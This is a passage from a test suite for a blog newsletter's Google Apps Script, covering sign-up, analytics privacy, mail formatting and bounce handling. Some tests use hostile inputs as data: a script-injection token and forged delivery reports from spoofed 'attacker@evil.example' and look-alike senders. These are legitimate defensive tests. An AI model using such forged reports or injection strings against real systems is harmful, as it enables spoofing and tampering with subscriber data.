    ctx.rec.props.POSTHOG_API_KEY = 'phc_test_key';
    const sent = [];
    ctx.UrlFetchApp.fetch = (_url, options) => { sent.push(JSON.parse(options.payload)); return {}; };
    const before = JSON.stringify(ctx.rec.rows);
    assert.match(JSON.stringify(ctx.doGet(req({ action: 'confirm', t: tok('1') }))), /subscription-confirmed/);
    assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: tok('1') }))), { ok: true });
    assert.equal(JSON.stringify(ctx.rec.rows), before);
    assert.deepEqual([ctx.rec.mails, sent, ctx.rec.notices], [[], [], []]);
  });

  it('a sign-up after unsubscribing gets a new confirmation link, and the old one stays dead', () => {
    const ctx = load([row('x@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
    ctx.doPost(req({ action: 'confirm', t: tok('1') }));
    ctx.doPost(req({ action: 'unsubscribe', t: tok('2') }));
    sub(ctx, 'x@x.io');
    const fresh = find(ctx, 'x@x.io')[6];
    assert.ok(fresh && fresh !== tok('1'));
    assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: tok('1') }))), { ok: false, error: 'invalid_token' });
    assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: fresh }))), { ok: true });
    assert.deepEqual(ctx.rec.notices.map((notice) => notice.args[1]), [
      'New newsletter signup', 'Newsletter unsubscribe', 'New newsletter signup',
    ]);
  });
});

describe('newsletter.gs: what the server-side events carry', () => {
  // Everything the script posts to PostHog while a reader signs up, confirms,
  // is reminded and leaves. The names of the events and their properties are
  // pinned from the source in scripts/server-events.test.mjs; this runs the
  // code and looks at the bytes.
  const journey = () => {
    const ctx = load([
      row('due@x.io', 'pending', 4, { confirm: tok('7'), unsub: tok('8') }),
      row('old@x.io', 'pending', 9, { confirm: tok('5'), unsub: tok('6') }),
    ]);
    ctx.rec.props.POSTHOG_API_KEY = 'phc_test_key';
    const sent = [];
    ctx.UrlFetchApp.fetch = (url, options) => { sent.push({ url, body: JSON.parse(options.payload) }); return {}; };
    ctx.doPost(req({ action: 'subscribe', email: 'Reader@Example.org', source: '/blog/' }));
    const confirm = find(ctx, 'reader@example.org')[6];
    const unsub = find(ctx, 'reader@example.org')[7];
    ctx.doGet(req({ action: 'confirm', t: confirm }));
    ctx.doPost(req({ action: 'subscribe', email: 'reader@example.org', source: '/blog/' }));
    ctx.handleRemindPending();
    ctx.doPost(req({ action: 'unsubscribe', t: unsub }));
    return { ctx, sent, tokens: [confirm, unsub, tok('5'), tok('6'), tok('7'), tok('8')] };
  };
  const hash = (email) => crypto.createHash('sha256').update(email).digest('hex');

  it('sends each step of a reader’s journey, to the configured host only', () => {
    const { sent } = journey();
    assert.deepEqual(sent.map((s) => s.body.event), [
      'blog_subscribe_pending', 'blog_subscribe_confirmed', 'blog_subscribe_duplicate',
      'blog_pending_expired', 'blog_pending_reminded', 'blog_unsubscribe',
    ]);
    for (const s of sent) assert.equal(s.url, 'https://eu.i.posthog.com/capture/');
  });

  it('files a reader’s events under a hash of the address, never the address', () => {
    const { sent } = journey();
    const ids = sent.map((s) => s.body.distinct_id);
    assert.deepEqual(ids, [hash('reader@example.org'), hash('reader@example.org'), hash('reader@example.org'), hash('old@x.io'), hash('due@x.io'), hash('reader@example.org')]);
    for (const id of ids) assert.match(id, /^[0-9a-f]{64}$/);
  });

  it('no event holds an address, a part of one, or a token', () => {
    const { sent, tokens } = journey();
    const bytes = JSON.stringify(sent.map((s) => s.body));
    assert.doesNotMatch(bytes, /@|example\.org|x\.io|reader/i);
    for (const token of tokens) assert.ok(!bytes.includes(token), 'a token was sent');
  });

  it('each event has exactly the properties the table pins', () => {
    const { sent } = journey();
    assert.deepEqual(sent.map((s) => [s.body.event, Object.keys(s.body.properties).sort()]), [
      ['blog_subscribe_pending', ['source']],
      ['blog_subscribe_confirmed', []],
      ['blog_subscribe_duplicate', ['source']],
      ['blog_pending_expired', ['days_since_signup']],
      ['blog_pending_reminded', ['days_since_signup']],
      ['blog_unsubscribe', ['method']],
    ]);
    assert.deepEqual(Object.keys(sent[0].body).sort(), ['api_key', 'distinct_id', 'event', 'properties', 'timestamp']);
  });

  it('sends nothing when no key is configured', () => {
    const ctx = load();
    let calls = 0;
    ctx.UrlFetchApp.fetch = () => { calls++; return {}; };
    ctx.doPost(req({ action: 'subscribe', email: 'reader@example.org' }));
    assert.equal(calls, 0);
  });
});

describe('newsletter.gs: the mail itself (issue 439)', () => {
  /** A mail as sent: its headers as a map of name to the list of values, and its two parts decoded. */
  const read = (mime) => {
    const [head, ...rest] = mime.split('\r\n\r\n');
    const headers = {};
    for (const line of head.split('\r\n')) {
      const at = line.indexOf(':');
      (headers[line.slice(0, at)] ??= []).push(line.slice(at + 1).trim());
    }
    const boundary = /boundary="([^"]+)"/.exec(head)[1];
    const parts = rest.join('\r\n\r\n').split(`--${boundary}`).slice(1, -1).map((part) => {
      const [partHead, body] = part.replace(/^\r\n/, '').split('\r\n\r\n');
      return { head: partHead, lines: body.trim().split('\r\n'), text: Buffer.from(body.replace(/\s+/g, ''), 'base64').toString('utf8') };
    });
    return { headers, parts, raw: mime };
  };
  const lesson = { guid: 'https://nidhi.today/blog/x/', subject: 'A lesson', html: `<p>Everyone’s money: ${'word '.repeat(700)}</p><a href="{{UNSUBSCRIBE_URL}}">leave</a>`, text: 'Everyone’s money. Leave: {{UNSUBSCRIBE_URL}}', url: 'https://nidhi.today/blog/x/' };
  const sendLesson = (ctx) => {
    const body = JSON.stringify(lesson);
    const mails = [];
    ctx.rec.onSend = (to, mime) => mails.push([to, read(mime)]);
    json(ctx.doPost(req({ action: 'send_post', sig: sign(body) }, body)));
    return mails;
  };
  const readers = () => [row('a@x.io', 'confirmed', 30, { unsub: tok('1') }), row('b@x.io', 'confirmed', 30, { unsub: tok('2') })];

  it('the reminder carries no unsubscribe header at all, never one that says "null"', () => {
    const ctx = load([row('due@x.io', 'pending', 4, { confirm: tok('3') })]);
    let mail;
    ctx.rec.onSend = (_to, mime) => { mail = read(mime); };
    ctx.handleRemindPending();
    assert.ok(mail, 'a reminder was sent');
    assert.equal(mail.headers['List-Unsubscribe'], undefined);
    assert.equal(mail.headers['List-Unsubscribe-Post'], undefined);
    assert.doesNotMatch(mail.raw, /null|undefined/);
  });

  // astro.config.mjs sets trailingSlash: 'always'. A page link without its
  // slash (/confirm?t=, /blog?utm=) works only through the host's redirect
  // keeping the query, so every link to the site is in the canonical form
  // (#448). A file (/rss.xml, the logo) keeps its name.
  const siteLinks = (text) => [...text.matchAll(/https:\/\/nidhi\.today(\/[^\s"'<>?#&]*)?/g)].map((m) => m[1] || '');
  const assertCanonical = (text, what) => {
    const links = siteLinks(text);
    assert.ok(links.length > 0, `${what}: no links to the site`);
    for (const path of links) {
      if (/\.[a-z0-9]+$/i.test(path)) continue;
      assert.ok(path.endsWith('/'), `${what}: a link without its slash: ${path || '(the bare host)'}`);
    }
  };

  it('every link to the site in the confirmation, welcome and reminder mails has its slash (#448)', () => {
    const ctx = load([row('due@x.io', 'pending', 4, { confirm: tok('3'), unsub: tok('4') })]);
    ctx.rec.props.SITE_URL = 'https://nidhi.today';
    const mails = [];
    ctx.rec.onSend = (_to, mime) => mails.push(read(mime));
    ctx.doPost(req({ action: 'subscribe', email: 'new@x.io' }));
    ctx.handleRemindPending();
    ctx.doPost(req({ action: 'confirm', t: tok('3') }));
    assert.equal(mails.length, 3, 'confirmation, reminder and welcome');
    for (const [i, mail] of mails.entries()) {
      for (const part of mail.parts) assertCanonical(part.text, `mail ${i + 1}`);
    }
    assert.ok(mails[0].parts.every((p) => p.text.includes('https://nidhi.today/confirm/?t=')));
    assert.ok(mails[2].parts.every((p) => p.text.includes('https://nidhi.today/unsubscribe/?t=')));
  });

  it('the confirmation mail promises at most one reminder, in both parts (#474)', () => {
    const ctx = load();
    let mail;
    ctx.rec.onSend = (_to, mime) => { mail = read(mime); };
    ctx.doPost(req({ action: 'subscribe', email: 'new@x.io' }));
    for (const part of mail.parts) {
      assert.match(part.text, /ignore this email\. You’ll get at most one reminder, and nothing after that\./);
      assert.doesNotMatch(part.text, /hear from us again/);
    }
  });

  it('the pages a link redirects to are at their canonical address (#448)', () => {
    const ctx = load([row('a@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
    ctx.rec.props.SITE_URL = 'https://nidhi.today';
    for (const [action, t] of [['unsubscribe', tok('2')], ['unsubscribe', 'not-a-token'], ['unsubscribe', tok('9')], ['confirm', tok('9')], ['confirm', tok('1')]]) {
      const page = ctx.doGet(req({ action, t }));
      assertCanonical(page.html, `GET ${action}`);
    }
    assert.equal(ctx.doPost(req({ action: 'unsubscribe', t: tok('2') })).s, JSON.stringify({ ok: true }));
    assertCanonical(ctx.doGet(req({ action: 'unsubscribe', t: tok('2') })).html, 'GET unsubscribe, already done');
  });

  it('a lesson carries the one-click headers, with the reader’s own address to post to', () => {
    const mails = sendLesson(load(readers()));
    assert.equal(mails.length, 2);
    for (const [to, mail] of mails) {
      const token = to === 'a@x.io' ? tok('1') : tok('2');
      assert.equal(mail.headers['List-Unsubscribe'].length, 1);
      assert.match(mail.headers['List-Unsubscribe'][0], new RegExp(`^<https?://[^<>\\s]+\\?action=unsubscribe&t=${token}>$`));
      assert.deepEqual(mail.headers['List-Unsubscribe-Post'], ['List-Unsubscribe=One-Click']);
    }
  });

  it('every copy of a lesson has its own Message-ID', () => {
    const ids = sendLesson(load(readers())).map(([, mail]) => mail.headers['Message-ID'][0]);
    assert.equal(new Set(ids).size, 2);
    for (const id of ids) assert.match(id, /^<[A-Za-z0-9._-]+@nidhi\.today>$/);
  });

  it('both parts are base64 in short lines, and decode to exactly what was written', () => {
    const [[, mail]] = sendLesson(load(readers()));
    assert.equal(mail.parts.length, 2);
    for (const part of mail.parts) {
      assert.match(part.head, /Content-Transfer-Encoding: base64/);
      for (const line of part.lines) assert.ok(line.length <= 76, `a line of ${line.length} characters`);
    }
    assert.match(mail.parts[0].head, /text\/plain; charset="UTF-8"/);
    assert.equal(mail.parts[0].text, `Everyone’s money. Leave: https://nidhi.today/unsubscribe/?t=${tok('1')}`);
    assert.match(mail.parts[1].head, /text\/html; charset="UTF-8"/);
    assert.ok(mail.parts[1].text.startsWith('<p>Everyone’s money: word word'));
    assert.ok(mail.parts[1].text.includes(`href="https://nidhi.today/unsubscribe/?t=${tok('1')}"`));
    // No line of the whole message is over the 998 characters a mail line may have.
    for (const line of mail.raw.split('\r\n')) assert.ok(line.length <= 998, `a line of ${line.length} characters`);
  });

  it('a GET on the unsubscribe address changes nothing and sends the reader to the page with the button', () => {
    const ctx = load(readers());
    const out = ctx.doGet(req({ action: 'unsubscribe', t: tok('1') }));
    assert.equal(find(ctx, 'a@x.io')[1], 'confirmed', 'a scanner following the link unsubscribes nobody');
    assert.ok(out.html.includes(`https://nidhi.today/unsubscribe/?t=${tok('1')}`));
    // A token that is not one goes nowhere useful.
    assert.match(ctx.doGet(req({ action: 'unsubscribe', t: '"><script>' })).html, /subscription-invalid/);
    // The POST still unsubscribes.
    assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('1') }))), { ok: true });
    assert.equal(find(ctx, 'a@x.io')[1], 'unsubscribed');
  });
});

describe('newsletter.gs: a sheet whose columns have moved is refused (issue 441)', () => {
  const lesson = JSON.stringify({ guid: 'https://nidhi.today/blog/x/', subject: 'S', html: '<p>{{UNSUBSCRIBE_URL}}</p>', text: 't', url: 'u' });
  const people = () => [
    row('reader@x.io', 'confirmed', 30, { unsub: tok('1') }),
    row('waiting@x.io', 'pending', 4, { confirm: tok('2'), unsub: tok('3') }),
  ];
  /** The sheet with a "notes" column put in after the first, as a hand edit would. */
  const moved = (ctx) => { for (const r of ctx.rec.rows) r.splice(1, 0, r === ctx.rec.rows[0] ? 'notes' : ''); };

  it('nothing is read, written or mailed, whatever is asked', () => {
    const ctx = load(people());
    moved(ctx);
    const before = JSON.stringify(ctx.rec.rows);
    const logged = [];
    ctx.console.error = (m) => logged.push(String(m));
    assert.deepEqual(json(ctx.doPost(req({ action: 'subscribe', email: 'new@x.io' }))), { ok: false, error: 'error' });
    assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('1') }))), { ok: false, error: 'error' });
    assert.match(ctx.doGet(req({ action: 'confirm', t: tok('2') })).html, /Something went wrong/);
    assert.deepEqual(json(ctx.doPost(req({ action: 'send_post', sig: sign(lesson) }, lesson))), { ok: false, error: 'error' });
    assert.throws(() => ctx.handleRemindPending(), /header row mismatch/);
    assert.deepEqual(json(ctx.doPost(req({ action: 'confirm', t: tok('2') }))), { ok: false, error: 'error' });
    vm.runInContext(`COUNT_TOKEN_SHA256_ = '${crypto.createHash('sha256').update('token').digest('hex')}';`, ctx);
    assert.deepEqual(json(ctx.doPost(req({ action: 'count' }, 'action=count&token=token'))), { ok: false, error: 'error' });
    const ts = String(Math.floor(NOW / 1000));
    assert.deepEqual(json(ctx.doPost(req({ action: 'scan_bounces', ts, sig: sign(`scan_bounces:${ts}`) }))), { ok: false, error: 'error' });
    assert.equal(json(ctx.doGet(req({ action: 'health' }))).checks.sheet_access.ok, false);
    assert.equal(JSON.stringify(ctx.rec.rows), before);
    assert.deepEqual(ctx.rec.mails, []);
    // The reason is in the log, for the owner; the caller is told nothing.
    assert.ok(logged.some((line) => /header row mismatch.*Missing or out of place: status/.test(line)), logged.join(' | '));
    // The lesson is not marked as sent: once the sheet is repaired it goes out.
    assert.equal(Object.keys(ctx.rec.props).filter((k) => k.startsWith('sent_guid:')).length, 0);
  });

  it('a column added after the last one changes nothing', () => {
    const ctx = load(people());
    for (const r of ctx.rec.rows) r.push(r === ctx.rec.rows[0] ? 'notes' : 'called');
    assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('1') }))), { ok: true });
    assert.equal(find(ctx, 'reader@x.io')[1], 'unsubscribed');
  });

  it('headers are compared without regard to case or stray spaces', () => {
    const ctx = load(people());
    ctx.rec.rows[0] = ctx.rec.rows[0].map((h) => ` ${h.toUpperCase()} `);
    assert.equal(json(ctx.doGet(req({ action: 'health' }))).checks.sheet_access.ok, true, 'health follows the same rule');
    assert.deepEqual(json(ctx.doPost(req({ action: 'unsubscribe', t: tok('1') }))), { ok: true });
  });

  it('the repair function still opens a sheet with a wrong header, since mending it is its job', () => {
    const ctx = load(people());
    ctx.rec.rows[0][8] = '';
    assert.throws(() => ctx.sheet_(), /header row mismatch/);
    assert.doesNotThrow(() => ctx.sheetUnchecked_());
    assert.match(SOURCE, /function migrateAddTokens\(\) \{\s*var sh = sheetUnchecked_\(\);/);
  });

  it('a lesson sent to nobody is not marked as sent, and says so', () => {
    const ctx = load([row('waiting@x.io', 'pending', 1, { confirm: tok('2'), unsub: tok('3') })]);
    const first = json(ctx.doPost(req({ action: 'send_post', sig: sign(lesson) }, lesson)));
    assert.deepEqual(first, { ok: true, sent: 0, failed: 0, no_recipients: true });
    assert.equal(Object.keys(ctx.rec.props).filter((k) => k.startsWith('sent_guid:')).length, 0);
    // The reader confirms; the same lesson, asked for again, now goes out.
    ctx.doGet(req({ action: 'confirm', t: tok('2') }));
    ctx.rec.mails.length = 0;
    const second = json(ctx.doPost(req({ action: 'send_post', sig: sign(lesson) }, lesson)));
    assert.equal(second.sent, 1);
    assert.deepEqual(ctx.rec.mails, ['waiting@x.io']);
  });
});

describe('newsletter.gs: a failed send is reported as a kind, never in the mail service’s words', () => {
  it('sorts the messages a mail service gives into a fixed list', () => {
    const ctx = load();
    const kinds = [...vm.runInContext('MAIL_ERROR_KINDS_', ctx)];
    assert.deepEqual(kinds, ['quota', 'rate_limited', 'invalid_recipient', 'auth', 'unavailable', 'other']);
    for (const [message, kind] of [
      ['Service invoked too many times for one day: email.', 'quota'],
      ['Daily limit exceeded for sending mail', 'quota'],
      ['Quota exceeded: Email recipients per day', 'quota'],
      ['User-rate limit exceeded. Retry after 2026-11-11T10:00:00Z', 'rate_limited'],
      ['Invalid To header: reader@example.org', 'invalid_recipient'],
      ['Recipient address rejected: reader@example.org', 'invalid_recipient'],
      ['Authorization is required to perform that action.', 'auth'],
      ['Service unavailable: Gmail', 'unavailable'],
      ['Something nobody has seen before, about reader@example.org', 'other'],
    ]) {
      assert.equal(ctx.mailErrorKind_(new Error(message)), kind, message);
      assert.ok(kinds.includes(ctx.mailErrorKind_(message)));
    }
    assert.equal(ctx.mailErrorKind_(undefined), 'other');
  });

  it('the event for a lesson that could not be sent to one reader holds no word of the message', () => {
    const ctx = load([row('reader@example.org', 'confirmed', 30, { unsub: tok('1') }), row('b@x.io', 'confirmed', 30, { unsub: tok('2') })]);
    ctx.rec.props.POSTHOG_API_KEY = 'phc_test_key';
    const sent = [];
    ctx.UrlFetchApp.fetch = (_url, options) => { sent.push(JSON.parse(options.payload)); return {}; };
    ctx.rec.onSend = (to) => { if (to === 'reader@example.org') throw new Error('Invalid To header: reader@example.org is not a valid address'); };
    const body = JSON.stringify({ guid: 'https://nidhi.today/blog/x/', subject: 'S', html: '<p>{{UNSUBSCRIBE_URL}}</p>', text: 't', url: 'u' });
    const out = json(ctx.doPost(req({ action: 'send_post', sig: sign(body) }, body)));
    assert.equal(out.failed, 1);
    const failed = sent.filter((e) => e.event === 'blog_newsletter_send_failed');
    assert.equal(failed.length, 1);
    assert.deepEqual(failed[0].properties, { guid: 'https://nidhi.today/blog/x/', reason: 'invalid_recipient' });
    assert.doesNotMatch(JSON.stringify(sent), /reader@|example\.org|Invalid To|not a valid/);
  });

  it('the event for a welcome mail that failed holds no word of the message either', () => {
    const ctx = load([row('reader@example.org', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
    ctx.rec.props.POSTHOG_API_KEY = 'phc_test_key';
    const sent = [];
    ctx.UrlFetchApp.fetch = (_url, options) => { sent.push(JSON.parse(options.payload)); return {}; };
    ctx.rec.onSend = () => { throw new Error('Quota exceeded for reader@example.org: Email recipients per day'); };
    ctx.doGet(req({ action: 'confirm', t: tok('1') }));
    assert.equal(find(ctx, 'reader@example.org')[1], 'confirmed', 'the reader is confirmed all the same');
    const failed = sent.filter((e) => e.event === 'blog_welcome_failed');
    assert.equal(failed.length, 1);
    assert.deepEqual(failed[0].properties, { reason: 'quota' });
    assert.doesNotMatch(JSON.stringify(sent), /reader@|example\.org|Quota exceeded|per day/);
  });
});

describe('newsletter.gs: one fan-out per lesson', () => {
  const body = JSON.stringify({ guid: 'https://nidhi.today/blog/x/', subject: 'S', html: '<p>{{UNSUBSCRIBE_URL}}</p>', text: 't', url: 'u' });
  const send = (ctx) => json(ctx.doPost(req({ action: 'send_post', sig: sign(body) }, body)));
  const list = () => [
    row('b@x.io', 'confirmed', 30, { unsub: tok('1') }),
    row('a@x.io', 'confirmed', 30, { unsub: tok('2') }),
    row('B@x.io', 'confirmed', 30, { unsub: tok('3') }),
    row('p@x.io', 'pending', 1, { confirm: tok('4'), unsub: tok('5') }),
  ];

  it('mails each confirmed address once, then answers already_sent', () => {
    const ctx = load(list());
    assert.deepEqual(send(ctx), { ok: true, sent: 2, failed: 0, skipped_already_sent: 0 });
    assert.deepEqual(ctx.rec.mails, ['a@x.io', 'b@x.io']);
    assert.equal(send(ctx).skipped, 'already_sent');
    assert.equal(Object.keys(ctx.rec.props).some((k) => k.startsWith('sending:')), false, 'claim released');
  });

  it('a second call for the same lesson during a send is told to come back', () => {
    const ctx = load(list());
    let inner;
    let started = false;
    ctx.rec.onSend = () => {
      if (started) return;
      started = true;
      inner = send(ctx);
    };
    const outer = send(ctx);
    assert.deepEqual(inner, { ok: true, sent: 0, failed: 0, partial: true, in_progress: true });
    assert.equal(outer.sent, 2);
    assert.deepEqual(ctx.rec.mails, ['a@x.io', 'b@x.io']);
  });

  it('a claim left by a run that died is taken over', () => {
    const ctx = load(list());
    ctx.rec.props['sending:https://nidhi.today/blog/x/'] = `${NOW - 8 * 60 * 1000}:dead`;
    assert.equal(send(ctx).sent, 2);
  });

  it('a run that was taken over does not release the newer claim', () => {
    const ctx = load(list());
    const key = 'sending:https://nidhi.today/blog/x/';
    ctx.rec.onSend = () => { ctx.rec.props[key] = `${NOW}:the-run-that-took-over`; };
    send(ctx);
    assert.equal(ctx.rec.props[key], `${NOW}:the-run-that-took-over`);
  });

  it('a bad signature sends nothing', () => {
    const ctx = load(list());
    assert.deepEqual(json(ctx.doPost(req({ action: 'send_post', sig: 'f'.repeat(64) }, body))), { ok: false, error: 'bad_signature' });
    assert.deepEqual(ctx.rec.mails, []);
  });

  it('accepts a request exactly as the sender signs it', () => {
    // The same body, secret and signature that scripts/test_newsletter_sender.py
    // checks against the Python sender: if either side changes how it signs,
    // one of the two tests fails before a lesson goes unsent.
    const fixture = JSON.parse(fs.readFileSync('scripts/fixtures/send-post-signature.json', 'utf8'));
    assert.equal(fixture.secret, SECRET);
    assert.equal(sign(fixture.body), fixture.hex);
    assert.match(fixture.body, /\\u00e9/, 'the body is ASCII: other characters travel as escapes');
    const ctx = load(list());
    const out = json(ctx.doPost(req({ action: 'send_post', sig: fixture.hex }, fixture.body)));
    assert.notEqual(out.error, 'bad_signature');
    assert.equal(out.ok, true);
    // One character of the body changed: refused.
    const other = load(list());
    assert.deepEqual(json(other.doPost(req({ action: 'send_post', sig: fixture.hex }, fixture.body.replace('A lesson', 'A lesson!')))), { ok: false, error: 'bad_signature' });
  });
});

describe('newsletter.gs: a handler that throws on GET (#987)', () => {
  // The workflow tries the health check and the bounce scan again when the
  // answer is not JSON, since Google's own error page is not. A fault this
  // script caught has to be told apart from that, so it is answered as JSON.
  const throwing = (action, how) => {
    const ctx = load([]);
    ctx.console.error = () => {};
    const handler = action === 'health' ? 'handleHealth_' : 'handleScanBounces_';
    vm.runInContext(`${handler} = function () { throw ${how}; };`, ctx);
    return ctx.doGet(req({ action }));
  };

  for (const action of ['health', 'scan_bounces']) {
    it(`${action}: answers fixed JSON, with nothing of the error in it`, () => {
      const out = throwing(action, "new Error('sheet 1AbC and sender@x.io')");
      assert.deepEqual(json(out), { ok: false, error: 'error' });
      assert.doesNotMatch(out.s, /1AbC|sender/);
    });

    it(`${action}: says locked when the wait for the sheet ran out`, () => {
      assert.deepEqual(json(throwing(action, 'lockTimeout_()')), { ok: false, error: 'locked' });
    });
  }

  it('a page a person opens still gets the page, not JSON', () => {
    const ctx = load([]);
    ctx.console.error = () => {};
    vm.runInContext("handleConfirm_ = function () { throw new Error('x'); };", ctx);
    assert.match(ctx.doGet(req({ action: 'confirm', t: tok('1') })).html, /Something went wrong/);
  });
});

describe('newsletter.gs: bounce scan', () => {
  const TS = String(Math.floor(NOW / 1000));
  const scan = (ctx, ts = TS, sig = sign(`scan_bounces:${ts}`)) => json(ctx.doGet(req({ action: 'scan_bounces', ts, sig })));
  const subscribers = () => [
    row('a@x.io', 'confirmed', 30, { unsub: tok('1') }),
    row('gone@x.io', 'confirmed', 30, { unsub: tok('2') }),
    row('waiting@x.io', 'pending', 2, { confirm: tok('3'), unsub: tok('4') }),
  ];
  // A reference as this script writes it into a mail to `to`, made `sentDaysAgo` days ago.
  const ref = (to, { sentDaysAgo = 2, secret = SECRET } = {}) => {
    const ts = String(Math.floor((NOW - sentDaysAgo * DAY) / 1000));
    return `${ts}.${crypto.createHmac('sha256', secret).update(`mail-ref:${to.toLowerCase()}:${ts}`).digest('hex').slice(0, 40)}`;
  };
  // What Gmail writes above a message it found signed by googlemail.com.
  const GOOGLE = 'Authentication-Results: mx.google.com; dkim=pass header.i=@googlemail.com header.s=20230601 header.b=abc; spf=pass (google.com: best guess record) smtp.helo=mail-sor-f41.google.com; dmarc=pass (p=QUARANTINE sp=QUARANTINE dis=NONE) header.from=googlemail.com';
  /**
   * A delivery report as Google writes it: multipart/report with a readable
   * part, a message/delivery-status part with one block per recipient, and
   * the returned mail. `recipients` are [address, action, status].
   */
  const report = (recipients, {
    from = 'Mail Delivery Subsystem <mailer-daemon@googlemail.com>', ageDays = 1, readable = 'Address not found',
    outerType = 'multipart/report; boundary="b1"; report-type=delivery-status', statusType = 'message/delivery-status',
    returned = recipients[0][0], returnedRef = ref(recipients[0][0]), returnedBody = 'Hello', auth = [GOOGLE], extraParts = [],
    to = 'updates@nidhi.today', returnedFrom = '"nidhi" <updates@nidhi.today>', preamble = [], epilogue = [], closing = ['--b1--', ''],
    outerExtra = [],
  } = {}) => ({
    getFrom: () => from,
    getDate: () => new Date(NOW - ageDays * DAY),
    getRawContent: () => [
      'Delivered-To: updates@nidhi.today', ...auth, ...outerExtra,
      `From: ${from}`, `To: ${to}`, 'Subject: Delivery Status Notification (Failure)', `Content-Type: ${outerType}`, `X-Failed-Recipients: ${recipients.map((r) => r[0]).join(', ')}`, '',
      ...preamble,
      '--b1', 'Content-Type: text/plain; charset="UTF-8"', '', readable, '',
      '--b1', `Content-Type: ${statusType}`, '',
      'Reporting-MTA: dns; googlemail.com', 'Arrival-Date: Mon, 09 Nov 2026 10:00:00 -0800 (PST)', '',
      ...recipients.flatMap(([to, action, status]) => [`Final-Recipient: rfc822; ${to}`, `Action: ${action}`, `Status: ${status}`, 'Diagnostic-Code: smtp; 550 5.1.1 no such user', '']),
      '--b1', 'Content-Type: message/rfc822', '',
      `From: ${returnedFrom}`, `To: ${returned}`, 'List-ID: nidhi blog newsletter <newsletter.nidhi.today>', `X-Nidhi-Ref: ${returnedRef}`, 'Subject: A lesson', '',
      returnedBody, '',
      ...extraParts,
      ...closing,
      ...epilogue,
    ].join('\r\n'),
  });
  const failed = (to, options) => report([[to, 'failed', '5.1.1']], options);
  const inbox = (ctx, ...messages) => { ctx.GmailApp.search = (_q, start) => (start === 0 ? messages.map((m) => ({ getMessages: () => [m] })) : []); };
  const untouched = (ctx) => assert.deepEqual(ctx.rec.rows.slice(1).map((r) => r[1]), ['confirmed', 'confirmed', 'pending']);

  it('every mail the script sends carries a reference made for its own recipient at that moment', () => {
    const ctx = load();
    let mime = '';
    ctx.rec.onSend = (_to, text) => { mime = text; };
    ctx.doPost(req({ action: 'subscribe', email: 'New@x.io' }));
    const written = /^X-Nidhi-Ref: (\S+)\r?$/m.exec(mime)[1];
    assert.equal(written, ref('new@x.io', { sentDaysAgo: 0 }));
    assert.match(written, /^[0-9]{10}\.[0-9a-f]{40}$/);
    assert.notEqual(ref('new@x.io'), ref('other@x.io'));
    assert.notEqual(ref('new@x.io'), ref('new@x.io', { sentDaysAgo: 3 }), 'each mail has its own');
    assert.notEqual(ref('new@x.io'), ref('new@x.io', { secret: 'b'.repeat(64) }), 'it depends on the secret');
  });

  it('marks the address a permanent failure report names, confirmed or still pending', () => {
    const ctx = load(subscribers());
    inbox(ctx, failed('gone@x.io'), failed('Waiting@x.io', { returned: 'waiting@x.io', returnedRef: ref('waiting@x.io', { sentDaysAgo: 1.9 }) }));
    assert.equal(scan(ctx).marked_bounced, 2);
    assert.equal(find(ctx, 'gone@x.io')[1], 'bounced');
    assert.equal(find(ctx, 'waiting@x.io')[1], 'bounced');
    assert.equal(find(ctx, 'a@x.io')[1], 'confirmed');
  });

  it('asks Gmail only for reports from Google’s delivery subsystem', () => {
    const ctx = load(subscribers());
    let asked = '';
    ctx.GmailApp.search = (q) => { asked = q; return []; };
    scan(ctx);
    assert.equal(asked, 'in:inbox from:mailer-daemon@googlemail.com newer_than:14d');
  });

  for (const [what, options] of [
    ['a message from anyone else, shaped like a report', { from: 'Someone <someone@example.com>' }],
    ['a sender whose name merely says mailer-daemon', { from: 'mailer-daemon <attacker@example.com>' }],
    ['a look-alike sender address', { from: 'mailer-daemon@googlemail.com.example.org' }],
    ['a sender that only ends with the address', { from: 'x@evil.example <y> <mailer-daemon@googlemail.com>' }],
    ['a stray bracket after the address', { from: 'mailer-daemon@googlemail.com>' }],
    ['a message that is not a delivery report by its type', { outerType: 'multipart/mixed; boundary="b1"' }],
    ['a report of another kind', { outerType: 'multipart/report; boundary="b1"; report-type=disposition-notification' }],
    ['a status part of another type', { statusType: 'text/plain' }],
    ['a returned mail with no reference', { returnedRef: '' }],
    ['a returned mail with a reference made without the secret', { returnedRef: ref('gone@x.io', { secret: 'b'.repeat(64) }) }],
    ['a returned mail whose reference is for someone else (the attacker’s own mail)', { returned: 'attacker@evil.example', returnedRef: ref('attacker@evil.example') }],
    ['a reference that only appears in the returned mail’s text', { returnedRef: '', returnedBody: `X-Nidhi-Ref: ${ref('gone@x.io')}` }],
    ['a reference from a mail sent before the reader’s current sign-up', { returnedRef: ref('gone@x.io', { sentDaysAgo: 13.8 }) }],
    ['a reference older than 14 days', { returnedRef: ref('gone@x.io', { sentDaysAgo: 20 }) }],
    ['a reference dated after the report that returns it', { returnedRef: ref('gone@x.io', { sentDaysAgo: 0.5 }) }],
    ['a report with a second returned mail', { extraParts: ['--b1', 'Content-Type: message/rfc822', '', `X-Nidhi-Ref: ${ref('gone@x.io')}`, '', 'x', ''] }],
    ['a report with a second status part', { extraParts: ['--b1', 'Content-Type: message/delivery-status', '', 'Final-Recipient: rfc822; gone@x.io', 'Action: failed', 'Status: 5.1.1', ''] }],
    // The leaked reference: a forwarded newsletter shows a real, fresh
    // reference for gone@x.io, and someone builds a report around it.
    // The transplant: someone copies a fresh reference for gone@x.io into a
    // mail of their own, gets Google's genuine report of its failure, and
    // passes that report on with its signature intact.
    ['a genuine Google report about someone else’s mail, addressed to them', { to: 'attacker@evil.example' }],
    ['the same addressed to both', { to: 'attacker@evil.example, updates@nidhi.today' }],
    ['a report whose returned mail was not sent from this script’s address', { returnedFrom: 'Attacker <attacker@evil.example>' }],
    ['a returned mail carrying two references', { extraParts: [] , returnedBody: 'x', returnedRef: `${ref('gone@x.io')}\r\nX-Nidhi-Ref: ${ref('gone@x.io')}` }],
